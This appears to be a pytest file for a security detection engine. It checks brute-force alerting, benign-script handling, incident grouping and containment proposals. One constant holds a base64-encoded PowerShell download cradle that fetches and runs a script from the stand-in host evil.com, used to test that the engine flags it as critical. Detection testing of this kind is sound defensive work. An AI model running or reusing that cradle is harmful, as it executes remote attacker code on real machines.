from conftest import SIGMA_DIR
from app.detection.engine import DetectionEngine

ENC_CRADLE = ("powershell.exe -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBu"
              "AGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AZQB2AGkAbAAuAGMAbwBtAC8AcwBoAGUAbABsAC4AcABzADEAJwApAA==")


def engine():
    return DetectionEngine(sigma_dir=SIGMA_DIR)


def test_bruteforce_alerts_once_then_continues(ev):
    eng = engine()
    n = eng.settings.brute_force_threshold + 3
    dets = [d for _ in range(n) for d in eng.evaluate(ev(0, channel="security", event_id="4625", user="administrator",
                                                          src_ip="10.30.0.5", logon_type="3"))]
    assert len([d for d in dets if not d.continuation]) == 1
    assert len([d for d in dets if d.continuation]) == 3


def test_bruteforce_uses_event_time(ev):
    eng = engine()
    n = eng.settings.brute_force_threshold + 1
    dets = [d for i in range(n) for d in eng.evaluate(ev(i * 3600, channel="security", event_id="4625", user="bob",
                                                          src_ip="10.30.0.9", logon_type="3"))]
    assert dets == []


def test_4672_is_not_a_detection(ev):
    assert engine().evaluate(ev(channel="security", event_id="4672", user="SYSTEM")) == []


def test_benign_admin_script_not_flagged(ev):
    cmd = r"powershell.exe -WindowStyle Hidden -ExecutionPolicy Bypass -File C:\admin\backup.ps1"
    dets = engine().evaluate(ev(channel="sysmon", event_id="1", process=r"C:\x\powershell.exe", command_line=cmd,
                                parent_process=r"C:\Windows\System32\svchost.exe"))
    assert dets == []


def test_encoded_cradle_detected_critical(ev):
    dets = engine().evaluate(ev(channel="sysmon", event_id="1", process=r"C:\x\powershell.exe", command_line=ENC_CRADLE,
                                parent_process=r"C:\Windows\explorer.exe"))
    ps = [d for d in dets if d.rule_id == "DET-EXEC-001"]
    assert ps and ps[0].severity.value == "critical"
    assert "IEX" in ps[0].matched_fields["decoded_command"]


def test_one_incident_per_brute_force(stack, ev):
    from conftest import feed

    feed(stack, [ev(i, channel="security", event_id="4625", user="administrator", src_ip="10.30.0.5", logon_type="3")
                 for i in range(6)])
    incs = stack.repo.list_incidents()
    assert len(incs) == 1
    det = stack.repo.list_detections(incs[0].id)[0]
    assert det.hit_count == 2 and det.matched_fields["failed_count"] == 6
    assert len([a for a in stack.repo.actions.values() if a.action_id == "block_ip_perimeter"]) == 1


def test_authorized_change_gets_no_containment_proposals(stack, ev):
    from conftest import feed

    feed(stack, [ev(0, channel="security", event_id="4720", user="svc_backup", subject_user="ansible_svc",
                    fields={"target_sid": "S-1-5-21-1-1011"}),
                 ev(2, channel="security", event_id="4732", subject_user="ansible_svc",
                    fields={"group_name": "Administrators", "group_sid": "S-1-5-32-544", "member_sid": "S-1-5-21-1-1011"})])
    incs = stack.repo.list_incidents()
    assert incs and all(i.severity.value == "low" for i in incs)
    assert not [a for a in stack.repo.actions.values() if a.action_id != "notify_and_ticket"]


def test_restart_safe_dedup_keys(ev):
    e = ev(channel="sysmon", event_id="1", process="powershell.exe", command_line=ENC_CRADLE)
    k1 = [d.dedup_key for d in engine().evaluate(e)]
    k2 = [d.dedup_key for d in engine().evaluate(e)]
    assert k1 == k2
